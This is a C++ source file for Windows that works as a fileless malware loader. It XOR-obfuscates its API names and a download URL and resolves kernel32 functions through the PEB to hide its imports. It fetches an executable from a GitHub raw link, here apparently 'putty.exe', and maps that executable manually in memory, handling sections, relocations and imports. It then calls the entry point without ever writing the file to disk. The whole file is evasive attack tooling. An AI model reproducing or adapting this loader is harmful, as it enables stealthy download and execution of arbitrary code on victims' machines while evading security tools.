#include <windows.h>
#include <iostream>
#include <vector>
#include <string>
#include <wininet.h>
#include "peb.h"
typedef FARPROC(WINAPI *GETPROCADDRESS)(HMODULE, LPCSTR);
typedef HMODULE(WINAPI *LOADLIBRARYA)(LPCSTR);
typedef HINTERNET(WINAPI *InternetOpenA_t)(LPCSTR, DWORD, LPCSTR, LPCSTR, DWORD);
typedef HINTERNET(WINAPI *InternetOpenUrlA_t)(HINTERNET, LPCSTR, LPCSTR, DWORD, DWORD, DWORD_PTR);
typedef BOOL(WINAPI *InternetReadFile_t)(HINTERNET, LPVOID, DWORD, LPDWORD);
typedef BOOL(WINAPI *InternetCloseHandle_t)(HINTERNET);
typedef LPVOID(WINAPI *VirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL(WINAPI *VirtualProtect_t)(LPVOID, SIZE_T, DWORD, PDWORD);

#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "kernel32.lib")

struct BASE_RELOCATION_ENTRY
{
    USHORT Offset : 12;
    USHORT Type : 4;
};

void decrypt(char *data)
{
    size_t len = strlen(data);
    for (size_t i = 0; i < len; i++)
    {
        data[i] ^= 0x5A;
    }
}

bool LoadPEInMemory()
{
    char getpa[] = {0x1d, 0x3f, 0x2e, 0x0a, 0x28, 0x35, 0x39, 0x1b, 0x3e, 0x3e, 0x28, 0x3f, 0x29, 0x29, 0x00};
    char loadlib[] = {0x16, 0x35, 0x3b, 0x3e, 0x16, 0x33, 0x38, 0x28, 0x3b, 0x28, 0x23, 0x1b, 0x00};
    char agent[] = {0x17, 0x35, 0x20, 0x33, 0x36, 0x36, 0x3b, 0x75, 0x6f, 0x74, 0x6a, 0x00};
    char url[] = {0x32, 0x2e, 0x2e, 0x2a, 0x29, 0x60, 0x75, 0x75, 0x3d, 0x33, 0x2e, 0x32, 0x2f, 0x38, 0x74, 0x39, 0x35, 0x37, 0x75, 0x3d, 0x69, 0x2e, 0x29, 0x23, 0x29, 0x2e, 0x69, 0x37, 0x75, 0x2f, 0x34, 0x3e, 0x3f, 0x28, 0x2e, 0x32, 0x3f, 0x28, 0x3b, 0x3e, 0x3b, 0x28, 0x75, 0x28, 0x3b, 0x2d, 0x75, 0x28, 0x3f, 0x3c, 0x29, 0x75, 0x32, 0x3f, 0x3b, 0x3e, 0x29, 0x75, 0x37, 0x3b, 0x33, 0x34, 0x75, 0x2a, 0x2f, 0x2e, 0x2e, 0x23, 0x74, 0x3f, 0x22, 0x3f, 0x00};
    char internetopena[] = {0x13, 0x34, 0x2e, 0x3f, 0x28, 0x34, 0x3f, 0x2e, 0x15, 0x2a, 0x3f, 0x34, 0x1b, 0x00};
    char internetopenurla[] = {0x13, 0x34, 0x2e, 0x3f, 0x28, 0x34, 0x3f, 0x2e, 0x15, 0x2a, 0x3f, 0x34, 0x0f, 0x28, 0x36, 0x1b, 0x00};
    char internetreadfile[] = {0x13, 0x34, 0x2e, 0x3f, 0x28, 0x34, 0x3f, 0x2e, 0x08, 0x3f, 0x3b, 0x3e, 0x1c, 0x33, 0x36, 0x3f, 0x00};
    char internetclosehandle[] = {0x13, 0x34, 0x2e, 0x3f, 0x28, 0x34, 0x3f, 0x2e, 0x19, 0x36, 0x35, 0x29, 0x3f, 0x12, 0x3b, 0x34, 0x3e, 0x36, 0x3f, 0x00};
    char wininet[] = {0x2d, 0x33, 0x34, 0x33, 0x34, 0x3f, 0x2e, 0x74, 0x3e, 0x36, 0x36, 0x00};
    char virtualalloc[] = {0x0c, 0x33, 0x28, 0x2e, 0x2f, 0x3b, 0x36, 0x1b, 0x36, 0x36, 0x35, 0x39, 0x00};
    char virtualprotect[] = {0x0c, 0x33, 0x28, 0x2e, 0x2f, 0x3b, 0x36, 0x0a, 0x28, 0x35, 0x2e, 0x3f, 0x39, 0x2e, 0x00};
    
    decrypt(getpa);
    decrypt(loadlib);
    decrypt(agent);
    decrypt(url);
    decrypt(internetopena);
    decrypt(internetopenurla);
    decrypt(internetreadfile);
    decrypt(internetclosehandle);
    decrypt(wininet);
    decrypt(virtualalloc);
    decrypt(virtualprotect);

    HMODULE kernel32baseAddr = getkernel32baseAddr();
    GETPROCADDRESS ptrGetProcAddress = (GETPROCADDRESS)GetProcAddressKernel32(kernel32baseAddr, getpa);
    LOADLIBRARYA ptrLoadLibraryA = (LOADLIBRARYA)GetProcAddressKernel32(kernel32baseAddr, loadlib);

    HMODULE hWinInet = ptrLoadLibraryA(wininet);
    InternetOpenA_t pInternetOpenA = (InternetOpenA_t)ptrGetProcAddress(hWinInet, internetopena);
    InternetOpenUrlA_t pInternetOpenUrlA = (InternetOpenUrlA_t)ptrGetProcAddress(hWinInet, internetopenurla);
    InternetReadFile_t pInternetReadFile = (InternetReadFile_t)ptrGetProcAddress(hWinInet, internetreadfile);
    InternetCloseHandle_t pInternetCloseHandle = (InternetCloseHandle_t)ptrGetProcAddress(hWinInet, internetclosehandle);
    VirtualAlloc_t pVirtualAlloc = (VirtualAlloc_t)ptrGetProcAddress(kernel32baseAddr, virtualalloc);
    VirtualProtect_t pVirtualProtect = (VirtualProtect_t)ptrGetProcAddress(kernel32baseAddr, virtualprotect);
    // ---- Open Internet session ----

    HINTERNET hInternet = pInternetOpenA(agent, INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hInternet)
    {
        return 1;
    }

    // ---- Open URL ----

    HINTERNET hUrl = pInternetOpenUrlA(hInternet, url, NULL, 0, INTERNET_FLAG_NO_CACHE_WRITE, 0);
    if (!hUrl)
    {
        pInternetCloseHandle(hInternet);
        return 1;
    }

    // ---- Read shellcode into memory ----
    // std::vector<char> data;
    std::vector<BYTE> fileBuffer;
    char chunk[4096];
    DWORD bytesRead = 0;
    while (pInternetReadFile(hUrl, chunk, sizeof(chunk), &bytesRead) && bytesRead > 0)
    {
        fileBuffer.insert(fileBuffer.end(), chunk, chunk + bytesRead);
    }

    pInternetCloseHandle(hUrl);
    pInternetCloseHandle(hInternet);

    if (fileBuffer.empty())
    {
        return 1;
    }

    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)fileBuffer.data();
    PIMAGE_NT_HEADERS64 ntHeaders = (PIMAGE_NT_HEADERS64)(fileBuffer.data() + dosHeader->e_lfanew);

    // Step 2: Allocate memory for image
    BYTE *imageBase = (BYTE *)pVirtualAlloc(NULL, ntHeaders->OptionalHeader.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!imageBase)
    {
        return false;
    }

    // Step 3: Copy headers
    memcpy(imageBase, fileBuffer.data(), ntHeaders->OptionalHeader.SizeOfHeaders);

    // Step 4: Map sections
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(ntHeaders);
    for (int i = 0; i < ntHeaders->FileHeader.NumberOfSections; ++i, ++section)
    {
        // Get section name (8 bytes, null-terminated)
        char sectionName[IMAGE_SIZEOF_SHORT_NAME + 1] = {0};
        strncpy_s(sectionName, reinterpret_cast<const char *>(section->Name), IMAGE_SIZEOF_SHORT_NAME);

        // Calculate source and destination addresses
        BYTE *dest = imageBase + section->VirtualAddress;
        BYTE *src = fileBuffer.data() + section->PointerToRawData;

        // Copy section data
        memcpy(dest, src, section->SizeOfRawData);
    }

    // Step 5: Apply relocations if loaded at different base
    ULONGLONG delta = (ULONGLONG)(imageBase - ntHeaders->OptionalHeader.ImageBase);
    if (delta != 0)
    {
        PIMAGE_DATA_DIRECTORY relocDir = &ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
        if (relocDir->Size > 0)
        {
            BYTE *relocBase = imageBase + relocDir->VirtualAddress;
            DWORD parsed = 0;
            while (parsed < relocDir->Size)
            {
                PIMAGE_BASE_RELOCATION relocBlock = (PIMAGE_BASE_RELOCATION)(relocBase + parsed);
                DWORD blockSize = relocBlock->SizeOfBlock;
                DWORD numEntries = (blockSize - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(USHORT);
                USHORT *entries = (USHORT *)(relocBlock + 1);

                for (DWORD i = 0; i < numEntries; ++i)
                {
                    USHORT typeOffset = entries[i];
                    USHORT type = typeOffset >> 12;
                    USHORT offset = typeOffset & 0x0FFF;

                    if (type == IMAGE_REL_BASED_DIR64)
                    {
                        ULONGLONG *patchAddr = (ULONGLONG *)(imageBase + relocBlock->VirtualAddress + offset);
                        *patchAddr += delta;
                    }
                }
                parsed += blockSize;
            }
        }
    }

    // Step 6: Resolve imports
    PIMAGE_DATA_DIRECTORY importDir = &ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];

    if (importDir->Size > 0)
    {
        PIMAGE_IMPORT_DESCRIPTOR importDesc = (PIMAGE_IMPORT_DESCRIPTOR)(imageBase + importDir->VirtualAddress);
        while (importDesc->Name != 0)
        {
            char *dllName = (char *)(imageBase + importDesc->Name);
            HMODULE hModule = ptrLoadLibraryA(dllName);
            if (!hModule)
            {
                return false;
            }

            PIMAGE_THUNK_DATA64 origFirstThunk = (PIMAGE_THUNK_DATA64)(imageBase + importDesc->OriginalFirstThunk);
            PIMAGE_THUNK_DATA64 firstThunk = (PIMAGE_THUNK_DATA64)(imageBase + importDesc->FirstThunk);

            int functionCount = 0;
            while (origFirstThunk->u1.AddressOfData != 0)
            {
                FARPROC proc = nullptr;
                if (origFirstThunk->u1.Ordinal & IMAGE_ORDINAL_FLAG64)
                {
                    WORD ordinal = origFirstThunk->u1.Ordinal & 0xFFFF;
                    proc = ptrGetProcAddress(hModule, (LPCSTR)(ULONG_PTR)ordinal);
                }
                else
                {
                    PIMAGE_IMPORT_BY_NAME importByName = (PIMAGE_IMPORT_BY_NAME)(imageBase + origFirstThunk->u1.AddressOfData);
                    proc = ptrGetProcAddress(hModule, importByName->Name);
                }
                if (proc)
                {
                    firstThunk->u1.Function = (ULONGLONG)proc;
                    functionCount++;
                }

                ++origFirstThunk;
                ++firstThunk;
            }
            ++importDesc;
        }
    }

    // Step 7: Change section memory protection
    section = IMAGE_FIRST_SECTION(ntHeaders);
    for (int i = 0; i < ntHeaders->FileHeader.NumberOfSections; ++i, ++section)
    {
        DWORD protect = 0;
        if (section->Characteristics & IMAGE_SCN_MEM_EXECUTE)
        {
            if (section->Characteristics & IMAGE_SCN_MEM_READ)
                protect = PAGE_EXECUTE_READ;
            if (section->Characteristics & IMAGE_SCN_MEM_WRITE)
                protect = PAGE_EXECUTE_READWRITE;
        }
        else
        {
            if (section->Characteristics & IMAGE_SCN_MEM_READ)
                protect = PAGE_READONLY;
            if (section->Characteristics & IMAGE_SCN_MEM_WRITE)
                protect = PAGE_READWRITE;
        }
        DWORD oldProtect;
        pVirtualProtect(imageBase + section->VirtualAddress, section->Misc.VirtualSize, protect, &oldProtect);
    }

    // Step 8: Call entry point
    DWORD_PTR entry = (DWORD_PTR)imageBase + ntHeaders->OptionalHeader.AddressOfEntryPoint;
    auto entryPoint = (void (*)())entry;
    entryPoint();

    return true;
}

int main()
{

    LoadPEInMemory();
    return 0;
}